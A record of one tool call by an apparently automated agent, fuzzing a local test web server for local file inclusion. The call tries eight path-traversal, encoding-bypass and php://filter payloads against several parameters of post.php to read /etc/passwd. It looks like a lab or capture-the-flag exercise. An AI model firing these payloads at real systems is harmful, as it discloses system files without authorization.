# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"root:","max-requests":8,"regexp-match":"(root:|Warning|blocked|denied|not allowed|Forbidden)","url":"http://127.0.0.1:32826/post.php?{{params(q)}}","variables":{"q":["id=../../../../../etc/passwd","file=../../../../../etc/passwd","page=../../../../../etc/passwd","include=../../../../../etc/passwd","path=../../../../../etc/passwd","id=....//....//....//....//....//etc/passwd","id=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd","id=php://filter/convert.base64-encode/resource=/etc/passwd"]}},"identifier":"lfi_param_fuzz"}
```

